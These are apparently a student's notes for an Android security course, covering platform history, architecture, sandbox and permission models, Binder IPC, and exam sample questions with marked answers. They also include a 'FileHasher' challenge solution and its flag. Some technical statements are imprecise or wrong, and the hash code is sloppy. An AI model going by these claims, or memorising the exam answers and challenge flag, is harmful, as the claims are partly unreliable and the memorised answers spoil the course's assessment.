---
title: "Mobile Security Simple (for real)"
lang: en
pages: 141
---

# Mobile Security Simple (for real)

![Image on page 1, not described yet](images/5445ef9832f7.webp)

## MOBILE SECURITY SIMPLE (FOR REAL)

![Image on page 1, not described yet](images/e92630c50c47.webp)

Gabriel Rovesti

**Disclaimer**

This file does not assume to be correct; it’s a careful rewriting of all the lesson recordings and challenges done as exercise. As noted by my info file on the course present on MEGA, this course is pretty much a DIY, so here you will find definitely everything you need, no more, no less.

Complete notes over all lectures, complete writeups and working solutions both in Java and Kotlin according to the specific case and all the questionnaires from lessons with related comments.

The themes are interesting, the course in structure would be, ideally. In practice, it is not. Consider for your reference:

- lectures are videorecorded and reuploaded each year with a questionnaire (so no lessons) - the students present challenge solutions themselves (so, only students do work)
- the questionnaire commenting is only long and most of the time boring
- many of them have written comments by me summarizing the really verbose (and often unneeded) comments by the teacher, many times just not useful, but there just to give more context, both to you and me
- the other dedicated lesson to practice is mostly useless considering it’s only discussion between peers, so basically we do all the work instead – good for “active learning”, completely useless from every other perspective. There’s a reason if this course it’s followed by a very few – apart from being in first semester where basically everything happens, but because of these modalities

If you like a DIY course this is for you, but for the reasons above, we were very few following this one, definitely for good reasons. I mean, if you like it, you do it for the content, not for anything else, like the Cybersecurity Bachelor course. But you decide, not me.

There were live demos which were not related to any specific lecture and other ones which are referred to specific set of slides, which are also indicated in the chapters names.

But still, there is this file, which comprehensively tries to give a better understanding overall. Feel free to reach me to feedback errors or something. Even saying thank you, it doesn’t kill me that much.

### 2 COURSE INTRODUCTION AND EXAM MODALITIES

The lessons structure is:

- a lesson dedicated to solving the challenges together (discuss and stuff) - not useful, the teacher will be present but it's only to discuss with the few other people
- a lesson dedicated to discussing and do the questionnaire on the recording the teacher puts for the week and where the solution of previous challenge will be discussed (also probably discussed the current ones to solve)

It is advised to present at least once to get some bonus points (aka, solve a challenge and make slides about it). You tell the teacher in advance the first of the two lessons, then on the second one you will present.

Advised structure: overview, resolving steps, flag part and security discussion.

The exam will be two hours, having:

- the theoretical part composed of 18 questions (1 hour)
- from 3 to 5 challenges according to their level of difficulty (1 hour)

Usually, there is no access to internet, but if there are sites that need to be accessed in the exam, the teacher will allow internet and will tell us the sites to use.

The theory finishes on the eleventh topic presented and last lessons are focused on Cybersecurity Master Students are gonna present projects at the end of the course (last two/three lessons slots) – interesting, but you can stay home safely. Also, an exam-like questionnaire will be released in one of the last lessons (I think the last one to be precise), which the undersigned, like all of the questionnaires, already put in MEGA.

We will have:

- Android Studio with Java
- Jadx
- Ghidra (these two if needed)
- (maybe) Apktool

If you manage to solve the challenges, this should be quite enough to pass the exam.

From information of exams from 2022/2023:

**Theoretical questions**

You will have 18 different multiple-answer questions covering all the topics addressed during the course. For each question, there will be three possible answers among which only one is correct. Some examples below.

Q1 - Assuming you have an Android user with a rooted device, which default security mechanism is still effective to protect the user among the following ones?

- R1 - The sandbox model (wrong)
- R2 - App isolation through unique UID (wrong)
- R3 - SELinux policies (correct)

Q2 - How would you design an Android anti-viruses that is supposed to inspect apps on a standard Android device?

- R1 - My anti-virus will perform a dynamic analysis of the target app to inspect its runtime behaviour (wrong)
- R2 - My anti-virus will perform a static analysis of the target app source code to inspect its behaviour (wrong)
- R3 - My anti-virus will perform a static analysis of the target app Manifest file to find known malicious patterns (correct)

**Practical questions**

You will have 5 practical questions with new problems that you have to face either by developing a malicious app that interacts with the victim one or by illustrating your solution in a write-up.

Considering the challenges requiring you to develop an app that interacts with the victim one, some examples of the modifications that you might see at the exam are as follows:

- if the flag was originally exposed by an exported component, at the exam the flag might be saved in a different location in the app, and you have to understand how to get it
- if the flag was saved in clear-text in the app, at the exam you might have the flag encrypted and you have to find the key for decrypting it
- if the flag was saved in a remote server which source code was previously shared with you, at the exam you might not have access to the web server and you have to inspect the logic of the app that interacts with the server to get the flag
- if the flag was exposed by a component that was simply exported, at the exam the component might have some protection mechanisms that prevent an interaction with it and you have to understand how to query it to get the flag

Concerning the reverse-engineering challenges, the modifications applied for the exam will very likely involve a new algorithm/logic to be understood for identifying the new flag value.

### 3 MOBILE OS HISTORY AND FOCUS ON ANDROID SECURITY (LECTURE 1)

(Note: these first challenges (§2 up to §7 and subsections) can be both written in Kotlin or Java, according to your preferences. In any case, it’s advised to write stuff in Java, cause in the exam we will be using that)

The first smartphone to be successfully introduced was the iPhone in 2007, marking a significant shift in the way we interact with technology. Subsequently, Google introduced Android in 2008, and Microsoft entered the market with Windows Phone in 2010.

One of the core aspects of the mobile ecosystem is mobile apps, which are the driving force behind the popularity of smartphones. Mobile apps provide developers with a platform to make their work accessible to a wide audience, but there must be incentives for developers to create and distribute them. Infact, smartphones can run “apps” as functionality, which can be delivered in form of games, apps or whatever functionality the user finds useful in a particular moment. The logic is *user-centric*.

To maintain a vibrant ecosystem of mobile apps, there must be incentives for developers to invest their time and resources in creating and maintaining them.

These incentives can be multifaceted:

- *Monetization***:** Developers can earn revenue through various means, including selling apps, offering in-app purchases, displaying ads, or implementing subscription models.
- *Market Reach***:** The widespread adoption of smartphones means developers have access to a vast global audience, making it an attractive platform for reaching users.
- *Innovation***:** Mobile app development offers opportunities for innovation and creativity, allowing developers to bring new ideas to life.
- *Portfolio Building***:** Developing successful mobile apps can enhance a developer's portfolio and career.

Let’s talk about Apple and its operating system iOS, the operating system that powers iPhones and iPads, is a closed-source system (source code of iOS is not publicly available or open for modification by anyone outside of Apple). This allows Apple to have full control over the software, allowing them to maintain a high level of security and consistency across all devices, otherwise not possible in a system as vastly spread across multiple brands and devices like Android is.

Apple's ecosystem is often described as a "*walled garden*" because it tightly controls what can be installed and run on its devices. Infact, Apple devices only mount iOS (in case of mobile) or macOS (in case of desktop) as their operating system and apps for iOS can only be distributed through the Apple App Store, and they undergo a rigorous review process to ensure quality, security, and compliance with Apple's guidelines, making the user experience as seamless as possible.

While it is still possible, since the first Apple versions it has become harder and harder the act of *jailbreaking* a device (process of circumventing Apple's restrictions to install unauthorized apps or modify the operating system, usually third-party services, and stuff like that); doing so can void warranties and introduce security risks not handled by the manufacturer.

Apple has a strategy that works: keeping it tightly monitored and secure has become a sort of status symbol, where the Apple devices hold a huge market share, because of the quality of the products themselves.

We then have a different approach, the Google one: an Open ecosystem. Google's involvement in the development of Android began in 2005 when they acquired Android Inc., a company that had been working on the Android operating system since 2003. Google recognized the potential of a mobile operating system and aimed to create a competitive alternative to iOS.

To compete with Apple, Google formed the "Open Handset Alliance" in 2007, a consortium of 84 companies collaborating on the development and promotion of the Android platform. This collaborative approach allowed various hardware manufacturers, carriers, and software developers to contribute to and benefit from the Android ecosystem.

One of the defining features of Android is its open-source nature. The *Android Open-Source Project (AOSP)* provides the source code for the Android operating system, allowing developers to modify and customize it. This open nature makes Android highly adaptable and suitable for a wide range of devices, including those not manufactured by Google (which are the minority, considering the Pixel devices).

Developers working with Android enjoy a high degree of flexibility:

- *App Distribution***:** Unlike iOS, Android allows "sideloading" apps, which means users can install apps from sources other than the official Google Play Store (third party services).
- *App Modification***:** Android's open nature makes it relatively easy to inspect, modify, and reverse engineer apps. While this offers flexibility, it can also present security challenges.
- *Customization***:** Developers can create custom versions of Android, known as custom ROMs, to cater to specific user preferences or needs.

Unlike iOS, the jailbreaking, called *rooting* for Android devices, is much easier and well-defined, allowing the users to gain more control and install custom software is relatively straightforward. While this provides users with more freedom, it also introduces security risks and potential vulnerabilities.

This approach ensured Google’s Android a widespread adoption, making it the most popular mobile operating system globally in terms of market share. Remember also, this diversity in hardware and software options provides users with choices but can also lead to fragmentation issues, where not all devices receive timely updates and security patches.

We also quote Microsoft and its entry into the mobile ecosystem with Windows Phone was marked by a unique strategy, which primarily targeted the enterprise market (having the same UI across all devices, from tablets, smartphones, PCs, called Metro). However, despite offering promising devices, Microsoft faced challenges that eventually led to the fading of Windows Phone.

Windows Phone devices were designed with features and capabilities specifically tailored to meet the needs of businesses and professionals. These features included robust security options, integration with Microsoft Office, and a user interface optimized for productivity. While promising, it wasn’t enough: there were no apps to keep users interested in the system (very few compared to the other OSes), it arrived in a complicated moment and possibly quite late in the smartphone panorama, having very few manufacturers to support it (Nokia, Acer, Toshiba, ZTE) and very few updates.

This below is the recap table on Android vs iOS:

![Image on page 9, not described yet](images/adab75047292.webp)

#### 4 ANDROID ARCHITECTURE: SECURITY MODELS AND APP COMPONENTS (LECTURE 2)

![Image on page 10, not described yet](images/6fbeae93f0ec.webp)

Android's architecture is designed as a layered stack, with each layer responsible for specific functions and interactions within the operating system. It consists of the following key layers:

1. Linux Kernel

- It provides core services such as hardware abstraction, memory and process management, and drivers for device hardware components. It handles all the applications logic and functionalities.
- The Linux Kernel acts as an intermediary between the hardware and the upper layers of the Android stack, ensuring that the hardware is utilized efficiently.

2. Hardware Abstraction Layer (HAL)

- This is a standardized interface for Android to interact with various hardware components. It can be considered as the connection between the software and hardware components.
- The HAL abstracts hardware-specific details, enabling Android to run on a wide range of devices with different hardware configurations
- Specifically, it allows binderized abstraction, allowing communication using IPC calls for newer Android devices (8.0 onward) or passthrough, abstracting base functionalities interacting with drivers low-level

3. Android Runtime (ART)

- Android's runtime environment changed from the Dalvik Virtual Machine (DVM) to the Android Runtime (ART) in later versions
- The first one allowed compatibility and creation of *.dex* files, which are smaller and allows more compatibility between the Java Virtual Machine (JVM) and runtime compilation
- The second one is responsible for executing Android application code written in Java or Kotlin. It uses Ahead-of-Time (AOT) compilation to convert bytecode into native machine code, improving app performance and efficiency
- It’s based on the Core Libraries, which provide the main features for executing an application

4. Native Libraries

- They consist of pre-compiled libraries written in C and C++ that are essential for Android's core functionalities. This again is a choice based on performance reasons.
- These libraries include components like the Surface Manager for graphics management, the Media Framework for multimedia support, and SQLite for database operations.

5. Application Framework Layer (Java API Framework)

- This layer provides developers with a set of high-level APIs and tools to build Android applications.
- It includes various managers and services; some notable ones are:
- *Activity Manager*
- Responsible for managing the lifecycle of Android applications, including launching, pausing, and stopping activities (UI components).
- Manages the back stack of activities, ensuring proper navigation and user interaction.
- *Content Provider*
- Enables data sharing and data access between different apps on the device.
- Provides a standardized interface to access and modify data from databases, files, or other sources.
- Ensures data security and access control through permissions.

6. System Apps and User Apps

- Android includes a set of system apps that come pre-installed on the device (on the system partition), such as the dialer, messaging, and settings apps.
- They cannot be uninstalled or pause their execution.
- They are considered more secure being part of the Android stock image.
- They have a subset of permissions, called previous permissions, which are a superpart given to system apps.
- User-installed apps are also part of this layer and are built on top of the Android framework.

Android apps are typically composed of several loosely coupled components that work together to provide various functionalities. These components include:

- *Activities*
- These represent individual screens or user interface elements within an app. Activities are responsible for presenting the app's user interface to the user.
- *Services*
- These run in the background and perform tasks that don't require a user interface, such as downloading data, playing music, or handling push notifications.
- *Broadcast Receivers*
- These components listen for system-wide or app-specific events (broadcasts) and respond to them (e.g. app that responds to incoming text messages)
- *Content Providers*
- These facilitate data sharing between apps.
- They allow one app to access and modify data stored by another app, such as contact information or app-specific settings.

We then specify the following:

1. Privilege Separation (Sandbox)

- Android enforces a security model that separates each app into its own isolated environment, often referred to as a "sandbox." This dedicates a memory specifically for the Android execution of a specific application and none of the other apps can interact with it.
- This sandboxing ensures that an app's data and code are isolated from other apps, enhancing security, and preventing unauthorized access.

2. Principle of Least Privilege (Permissions)

- Android follows the principle of *least privilege*, which means that apps should only have access to the resources and capabilities they need to function.
- To achieve this, Android uses a permissions system. When you install an app, it may request certain permissions (e.g., access to your camera, location, or contacts). These permissions specify what resources or data the app can access.
- Users have the option to grant or deny these permissions during installation or while using the app. This allows users to control the level of access apps have to their device's resources. The unwritten rule is to have a bar minimum of required permissions.

A particularly important file is the AndroidManifest.xml file is a crucial component of every Android app.

- It contains essential information about the app's structure, components, permissions, and other metadata.
- This file serves as a blueprint for the Android operating system, detailing how the app should be installed, executed, and interact with the device and other apps.
- Package name is an app unique identifier
- Example: "com.facebook.katana"
- Package name constraints on an Android device and on the Play Store

Unlike traditional console-based programs, Android apps do not have a central "*main*" function.

- They consist of various components, and the Android OS manages their lifecycle.
- Android apps primarily interact with users through a graphical user interface (GUI).
- Users interact with elements such as buttons, text fields (EditText), checkboxes
- There is no command line interface (CLI) involved

Many aspects of Android app development are *event-driven.* This means that actions and responses are triggered by events or user interactions. The process often involves two steps:

- Developers register event listeners (also known as event handlers or callbacks) for specific UI elements or system events.
- When the associated event occurs (e.g., a button is clicked), the registered callback is invoked, allowing the app to respond to the event.

An Activity in Android is a fundamental component that represents a single screen with a user interface.

- It serves as the entry point for user interaction within an app and encapsulates the user interface and associated logic for a specific task or screen
- You can have multiple ones active at the same time and each one defines a UI
- It is possible to define a main one
- We can also have multiple running at the same time, each with a lifecycle of various states, used to manage the behaviour of said ones during user interaction.
- The apps can have no activity; also, an Android app has many entry points as much as the number of exported components (which means that other apps can call it)
- It the app allows it, an external app can start these activities at will
- They have their own lifecycle (which will be analyzed in next lessons)

A Service in Android is a component that performs tasks in the background, independently of the user interface, and often for an extended period.

- It performs an action in the background for some period of time, regardless of what the user is doing in foreground (the user could be switching between activities)
- They are typically used for tasks that don't require a user interface, such as downloading files, playing music, handling push notifications, or monitoring sensors
- They are suitable for tasks that should run persistently or for a long duration. Also, they do not provide any kind of UI

Broadcast Receiver is a component in Android that listens for system-wide events or custom broadcast messages.

- When a relevant event occurs, the system delivers it to the registered broadcast receiver, allowing the app to respond to or process the event
- They have a well-defined entry point as well
- The system can deliver these events even to apps that are currently not running
- They are designed to respond to events such as incoming SMS messages, battery state changes, screen on/off events, network connectivity changes, and more

Content Provider in Android is an object that manages and allows controlled access to a shared set of app data.

- They provide a high-level API that allows other apps and services to query, interact with, and potentially modify this data, even if they are from different applications.
- They allow other apps to share the same data in various formats (e.g., SQLite databases, files, or remote servers) through a consistent and structured interface
- They abstract away the storing mechanism

Communication between apps happens with the so-called Inter-Process Communication (IPC) mechanisms built on top of the Binder component in Android, core component allowing communication between different and separate processes overall managed by the Android OS itself.

The following IPC mechanisms are built on top of the Binder:

1. Intents

- Commands and data delivered to components

2. Messengers

- Objects supporting message-based communication

3. Content providers

- Components exposing cross-process data management interface

4. AIDL (Android Interface Definition Language)

- Tool that lets users abstract away IPC. It is used to construct C++ or Java bindings so that this interface can be used across processes, regardless of the runtime
- Enables a client to call a remote object as if it was a local one

The following are notable use cases:

- Notation: "A. X" refers to app A's component X
- A. X wants to start A. Y (Example: "Go to next activity")
- A. X wants to send data to B. Z
- Note: each component has its life cycle! A. Y could already be "started”

We have distinct types of Intents:

- Explicit
- The intent "explicitly" specifies which component it wants to talk to
- It specifies the target's full package name / component
- The sender knows the exact identity of the target component within an app (e.g., activity, service, broadcast receiver) and specifies it in the intent; this way they will be considered more secure
- A reference link from slides here
- This example from figure below specifies data and intent sending

![Image on page 14, not described yet](images/45453421cf89.webp)

- Implicit
- The intent just describes the type of action to perform (and, optionally, some data)
- The intent includes an action, which is a string that describes what kind of action should be performed (e.g., "VIEW," "SEND," "DIAL").
- In the following figure, intent is sent around the system, with the hope that some other apps will do something about it when the specific action is parsed

![Image on page 14, not described yet](images/a1eab03bf13d.webp)

Intent filters are a critical mechanism in Android that allow apps to declare their capabilities and specify what types of implicit intents they can handle.

- They are a declaration in an app's manifest file that specifies the types of implicit intents that a particular component (e.g., an activity, service, or broadcast receiver) can respond to.
- Intent filters essentially say, "My component X can handle intents of type \< TYPE\>." - This allows the Android system to know that a specific component within an app can respond to certain types of actions - the "system" knows that it can count on X

Now let’s talk about the Android Security Model, which is composed by:

1) Sandbox Model

- Each app runs in its own isolated environment or "sandbox." This means that apps are restricted in their interactions with other apps and system resources.
- Each app has its UID (User ID) and dedicated data directory and the /data/system/packages.list file contains all the information (similarly on how in Linux, one UID identifies a single user).

![Image on page 15, not described yet](images/38e1da75ec96.webp)

- Sandboxing helps prevent malicious or poorly designed apps from affecting the overall system or other apps. Apps can only access resources and data that they have explicit permission to access, because we have separate data folders for each app

2) Permission Model

- This is used to control access to sensitive resources and data.
- Apps must request and be granted specific permissions to perform certain actions or access particular resources with a *fine-grained* principle (designed to grant or deny access to various device features and data, such as the camera, location, contacts, and more)
- Permissions are declared in the AndroidManifest file, and users are informed about the requested permissions when they install or update an app, but they are granted in different moments according to their severity level (for example location which is a dangerous one, because it accesses the personal data).
- Also, there are the related permissions, which are mapped into the same GID 3) App Signature
- Android apps are signed with digital certificates by developers themselves
- Here there is no Certification Authority, so there is no safe way to know for sure if a developer is safe or not, cause the signature it’s double-checked
- The Android system checks the app's signature to ensure that updates come from the same source as the original app.
- We then see if the signature and the package is the same, it means it’s the same app installed, so we install the previous version.
- In any case, even sharing the same name, we get the app credentials coming from the signature.
- System apps are signed by several platform keys
- Platform keys are generated by the entity responsible for the Android image running 4) SELinux (Security-Enhanced Linux)
- This is a security mechanism that enforces mandatory access controls in the Linux kernel and it’s a MAC control in the Linux kernel. It follows a list of policies of action to perform and to ban and on Android is integrated as a modified version of SELinux
- SELinux helps prevent privilege escalation attacks by defining security policies that govern which processes and apps can access various resources.
- It isolates system daemons and apps in different security domains, and it defines access policies for each domain
- Enforcing mode is applied to system daemons, while permissive mode is applied to apps 5) Verified Boot
- This is a security feature that ensures the integrity of the Android OS and prevents booting compromised or tampered images.
- It is performed by the kernel through an RSA public key saved into the boot partition
- It uses cryptographic signatures to verify the integrity of the bootloader, kernel, and system image during the boot process - device blocks are checked at runtime
- Each device block is hashed, and the hash value is compared to the one of the original blocks.
- The kernel itself is verified through a key that is burned into the device
- If the verification fails, the device may enter a "bricked" state, preventing it from booting into an insecure or compromised system

##### 4.1 QUESTIONNAIRE 1 – LECTURE 2

![Image on page 16, not described yet](images/8991120eab9a.webp)

![Image on page 16, not described yet](images/d1a2f20e3540.webp)

![Image on page 17, not described yet](images/af2d821d24d4.webp)

There is a separation between user space and kernel space, that’s why the above has dedicated processes reasoning.

![Image on page 17, not described yet](images/33d2ad4b84f3.webp)

![Image on page 17, not described yet](images/d4f018147289.webp)

![Image on page 17, not described yet](images/751be7c3592b.webp)

![Image on page 18, not described yet](images/dcfcb226d63b.webp)

![Image on page 18, not described yet](images/313f227adb14.webp)

![Image on page 18, not described yet](images/aac5df34aaa3.webp)

![Image on page 18, not described yet](images/4db44388a49a.webp)

##### 4.2 CHALLENGE 1 – FILEHASHER

Useful general commands:

```
adb logcat
```

*adb logcat -s MOBIOTSEC* (for challenges, to see if there are messages launched with this tag) Challenge description:

*You will need to write an app (with package name "com.example.maliciousapp") that exports a functionality* *to compute the SHA256 hash of a given file. You will need to define an activity with an intent filter for the* *"com.mobiotsec.intent.action.HASHFILE" action. The system will start your activity and ask you for hashing a* *file. The file path is specified in the Uri part of the intent you receive (which you can access with* *Intent.getData()).*

*You need to put the calculated hash in a result intent (under the "hash" key, see below) and in hexadecimal* *format. To help you debug problems, the system will add in the log what the content of the file was, what it* *was expecting as the result hash, and what it found from your reply. If the expected hash and the one from* *your app match, the flag will be printed in the logs.*

*Example on how to pass the hash back:*

```
// calculate hash
String hash = calcHash(filePath);
// return the hash in a "result" intent
Intent resultIntent = new Intent();
resultIntent.putExtra("hash", hash);
setResult(Activity.RESULT_OK, resultIntent);
```

*finish()*

Useful documentation for solving this challenge:

- Activity: *https://developer.android.com/reference/android/app/Activity*
- Explicit and implicit intents: *https://developer.android.com/guide/components/intents-filters*
- MessageDigest: *https://developer.android.com/reference/java/security/MessageDigest*
- Hex class: *http://javadox.com/org.bouncycastle/bcprov-* *jdk15on/1.50/org/bouncycastle/util/encoders/Hex.html*

Solution \<activity android:name=".HashFileActivity" android:exported="true"\> \<intent-filter\> \<action android:name="com.mobiotsec.intent.action.HASHFILE" /\> \<category android:name="android.intent.category.DEFAULT" /\> \<data android:mimeType="text/plain" /\> \</intent-filter\> \</activity\>

Meanwhile, we learn how to create an Activity and we need to handle its lifecycle; for example, in the following code, we leverage on the onCreate() method to get the file path of the file, calculating the hash and then calling the specific intent we want, setting the result accordingly.

For this, we might want to use a function, in which we digest the overall content of the stream input file, we buffer it and using an SHA256 implementation, convert the overall input in bytes, then reading it accordingly.

The main is actually reading the file (which needs to be in URI format); then, the right part is reading the whole thing with InputStream/BufferedReader and converting everything to string; the hash is sent by the victim app, and we need to read the bytes with the message digest, update them with the last indice of the read and then converting it to an hex string. This way, we will return the correct thing. The right code is: package com.example.maliciousapp; import android.app.Activity; import android.content.Intent; import android.net.Uri; import android.os.Bundle; import java.io.BufferedReader; import java.io.InputStream; import java.io.InputStreamReader; import java.security.MessageDigest;

import java.security.NoSuchAlgorithmException; import java.nio.file.\*; import android.util.Log;

```
public class HashFileActivity extends Activity {
```

@Override

```
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
    }
    protected void onStart() {
        super.onStart();
        Intent intent = getIntent();
        // Get the data from the received intent
        Uri data = intent.getData();
        // Calculating hash
        String hash = "";
        try {
            InputStream input = getContentResolver().openInputStream(data);
            BufferedReader reader = new BufferedReader(new InputStreamReader(input));
            StringBuilder stringBuilder = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) {
                stringBuilder.append(line);
            }
            // Pass the content as a string to calculateHash
            hash = calculateHash(stringBuilder.toString());
        } catch (Exception e) {
            e.printStackTrace();
        }
        Intent resultIntent = new Intent();
        resultIntent.putExtra("hash", hash);
        setResult(Activity.RESULT_OK, resultIntent);
        finish();
    }
    private String calculateHash(String data) {
        String hash = "";
        try {
            // Calculate SHA-256 hash of the data
            MessageDigest md = MessageDigest.getInstance("SHA-256");
            byte[] digest = md.digest(data.getBytes());
            md.update(digest);
            // Convert the digest to a hexadecimal string
            StringBuilder hexString = new StringBuilder();
            for (byte b : digest) {
                String hex = Integer.toHexString(0xFF & b);
                if (hex.length() == 1) {
                    hexString.append('0');
                }
                hexString.append(hex);
            }
            hash = hexString.toString();
        } catch (NoSuchAlgorithmException e) {
            e.printStackTrace();
        }
        return hash;
    }
}
```

We then build the project creating the APK; all you need to do is:

- having in the Device Manager (accessible in the menu on the right or the icon with the phone and the Android robot) a device with API running – in other words, a device up and running
- going into “Build \> Build bundle(s) / APK (s)” to have the APK (found clicking “Locate” on the message generated or in “AndroidStudioProjects \> AppName \>

```
app > build > outputs > apk > debug”
```

- it should be called app-debug.apk
- have a terminal window in which you can launch *adb logcat* and you should be good to go
- otherwise, click “Logcat” tabbed window inside Android Studio

Inside *logcat* command, you can see if the execution was correct or not; if empty, you see this:

```
10-10 12:35:37.047 21553 21553 I MOBIOTSEC: /data/YM3oPnYG.dat
```

The execution of the code above gives:

```
10-10 12:35:37.353 21553 21553 I MOBIOTSEC: Good job! The expected hash
and the received hash match! The flag is FLAG{piger_ipse_sibi_obstat}
```

At execution time, this syntax is needed:

```
python3 filehasher_checker.py [-h] victimapp_apk_path malapp_apk_path
```

To make it work:

```
python3 filehasher_checker.py victim.apk app-debug.apk
```

### 5 PROCESS COMMUNICATION AND ANDROID PERMISSIONS (LECTURE 3)

From the eyes of an application:

- Android is based on Linux
- Each app has its own Linux user ID
- It shares many features, but a unique one is the user identifier
- There are ways to setup apps so that they share the user ID
- Each app lives in its own security *sandbox*
- Standard Linux process isolation (for permissions)
- Restricted file system permissions

After app installation:

- Such app will be associated with its own UID
- The UID number has a specific meaning
- Over 1000 is for system apps, over 10000 is for third-party apps - Every app has a private directory
- /system for system apps, /data for user-installed apps
- This is also called “internal storage”, having no ways for other apps to access it
- There are ways to setup apps so that they share the user ID
- This is done via SharedUserId, which is defined in AndroidManifest.xml and defines the shared parameters (more here)

Given the app isolation model, this means apps run in separate processes and being in sandbox means they can’t:

- talk with each other (unless we rely on IPC Communication mechanisms)
- do anything security-sensitive (only assignment of UID and the private directory)

How is it possible for an application to even show an activity if it’s isolated – doing something interesting?

This is when architecture & security get mixed up: traditional OSes (like Windows, Linux and also Android) have two levels of security inside Android architecture (see figure on the right):

- The *vertical* separation, called *security boundary*, is kind of practical and it’s automatical for Android apps to be separated between each other coming from the Android sandbox model - The *horizontal* separation is *between the user space and the kernel space*
- The user-space is where libraries and

![Image on page 22, not described yet](images/da7095752e4a.webp)

applications create and where the amount of memory dedicated to the user belongs to – this is the space where user processes live

- The kernel-space is where the actual OS lives - strictly reserved for running a privileged operating system kernel, kernel extensions, and most device drivers
- The component allowing such communication between spaces is the Binder. Let’s start with an example, like *storing a file*:
- The process can’t access to the physical hard drive (would be too dangerous)
- The process must ask the OS
- The developer uses high level APIs, with languages like Java, like this one:

![Image on page 23, not described yet](images/1b286f391b8c.webp)

- Under the hood, again the process needs to ask the OS, and everything will be translated in a set of system calls, like the ones below, in the case *saving a file*:

![Image on page 23, not described yet](images/45aef704bf00.webp)

The component able to translate these calls from higher-level to architecture ones is the Binder: syscalls are actually invoked following the architecture convention, keeping in mind the differences:

- x86 (Reference: https://syscalls.w3challs.com/?arch=x86)
- syscall number in "eax", arguments in "ebx", "ecx", "edx", "esi", "edi", ...
- execute instruction "int 0x80"
- return value in "eax"
- x86-64 (Reference: https://syscalls.w3challs.com/?arch=x86\_64)
- syscall number in "rax", args in "rdi", "rsi", "rdx", "rcx", "r8", "r9", …
- execute instruction "int 0x80" or "syscall"
- return value in "rax”
- ARM (Reference: https://syscalls.w3challs.com/?arch=arm\_strong)
- execute instruction "swi" or "svc"
- syscall number in "r7", args in "r0", "r1", "r2", ...
- return value in "r0”

Other references can be found here: https://syscalls.w3challs.com/ or invoking the “man syscall” command, seeing the manual for architecture the registers or viceversa:

![Image on page 23, not described yet](images/950b5acddd88.webp)

![Image on page 23, not described yet](images/bb5526a0cac2.webp)

Some requests might be accessing the current location, sending SMS, display in UI, playing sounds, talking to other apps, etc. Others might be “harder” ones.

For example, a call to getLastLocation() has these steps:

- App invokes Android API
- Say for instance LocationManager.getLastLocation()) (reference here)
- We are still within the app’s sandbox, running on underprivileged process - Then, the service getting called use the privileged API at the system level

```
•  LocationManagerService.getLastLocation() (reference here)
```

- We are now in a “privileged” service

We rely on the Binder because we don’t want to write everything manually, translating APIs to set of system calls (something like “crossing the bridge”) – have a read here. This allows for:

- Remote Procedure Call (RPC)
- Used to call other processes on the remote system like it happened locally - Inter-Process Communication (IPC)
- Mechanisms provided by the OS to manage shared data

There can be security issues regarding these entry points, between the apps and the system specifically, so recent Android fixes needed to be made to address these issues.

In this below example, we see an application trying to access the Location service (Binder RPC):

![Image on page 24, not described yet](images/87bb07bad7df.webp)

Some comments here:

- This interaction is allowed by the AIDL (interface used to define the functions and their interfaces to expose functionalities to clients – from previous lecture)
- Proxy/LocationManagerService running in the user space,

Stub/LocationManager running inside the non-privileged space

- Here, Proxy and Stub are automatically generated starting from AIDL - As soon as the API gets called, the Binder intersects and forwards the location to the privileged process
- When it’s requested, it will return the right location value, going back to the client component

Let’s discuss about the Binder internals:

```
-  /dev/binder
-  ioctl syscall
```

- Multi-purpose syscall, to talk to drivers
- The Binder kernel driver takes care of it, dispatches messages and returns replies

Consider the many “Managers” in Android: Activity, Package, Telephony, Resource, Location, Notification (these and services are all visible in “adb” via command “adb shell service list”).

How do apps talk to each other?

- High-level API: Intents
- Under the hood: Binder calls

The procedure activated by the Binder is called *multiprocedure call*, where we have intents/content providers to deal with. In this example, we have an application A which wants to start an activity X belonging to another application B (Binder IPC \[using an Intent\]: A B. X in the following figure):

![Image on page 25, not described yet](images/94441f0fad29.webp)

We effectively start an activity, and the *Binder Driver* understands what it means, needing the *ActivityManager* service (to manage all activities inside of Android). It understands it needs information from the outside of the application and replies accordingly to the request, then the final information is forwarded to the activity. This is all summarized by the following figure:

![Image on page 25, not described yet](images/e5c021dad826.webp)

From a security perspective, an app cannot always do all these things:

- It has a private folder
- It can start other apps (always exporting the main activity)
- It can show things to the screen (when it’s foreground)
- It can’t
- open internet connection
- get current location
- write on external storage
- and so on – every permission must have an associated one to the external storage

Discussing about the Android Permission System (overview here, reference here):

- The Android framework defines a long list of permissions
- An application can request a permission according to the security-sensitive level and each of these “protects” security-sensitive capabilities
- The ability to “do” something sensitive
- Open Internet connection/send SMS, etc.
- The ability to “access” something sensitive
- Accessing location/user contacts, etc.

Right here, there are many examples of permissions (the link for the Internet one you see from figure here):

![Image on page 26, not described yet](images/e9c382301493.webp)

There are many Permission Protection Levels (documentation here):

- *Normal*
- They are invisible to the user, because they are automatically granted and allow to access sensitive resources
- They are used by the Android OS has access rights to specific resources (e.g. Internet) - *Dangerous*
- These permissions require manual permission from the user
- Examples of these are location, contacts, etc.
- *Signature*
- A way for two different apps to declare a permission and make it available for both
- Only apps with same signature can declare the same permission, protected even if customized
- *SignatureOrSystem*
- Permission to either system apps or app with same signatures (app with platform keys

```
for the specific Android version)
```

To grant dangerous permission (documentation here), we have to distinguish two cases:

1) Runtime requests

- If device's API level ≥23 (Android 6) AND app's *targetSdkVersion* ≥23 - Some facts
- The user is not notified at install time
- The app initially doesn't have the permission, but it can be run
- App needs to ask at runtime ("runtime prompt")

The user has the option to disable dangerous permissions, with a runtime dialogue like:

![Image on page 27, not described yet](images/eeb7a1f87fab.webp)

2) Install-time requests

- If device's API level \< 23 (Android 6) OR app's targetSdkVersion \< 23
- Some facts:
- The user is asked about all permissions at installation time
- If user accepts: all permissions are granted
- If user does not accept: app installation is aborted

This time around, users *do not* have the option to disable them.

The user only had the full list of permission, like this:

![Image on page 27, not described yet](images/9a4a87f61b9d.webp)

To properly compare runtime and install-time prompts:

- *Runtime*
- Pros
- Users can install apps without giving all permissions
- Users have contextual information to decide accept/reject
- Permissions can be selectively enabled/disabled
- Cons
- Multiple prompts can be annoying
- *Install time*
- Pros
- No annoying prompts after installation
- Cons
- "All-or-nothing", grant all permissions or app can't be installed
- No contextual info to take informed decisions

Permissions are organized in *groups* and *organized at a group level*

- Example: User grants X → all permissions in X's group are automatically granted if an app's update asks for them
- Security implications: difficulties in revocation, limited customization

The following figure represents an example of permission groups:

![Image on page 28, not described yet](images/c44f38e220df.webp)

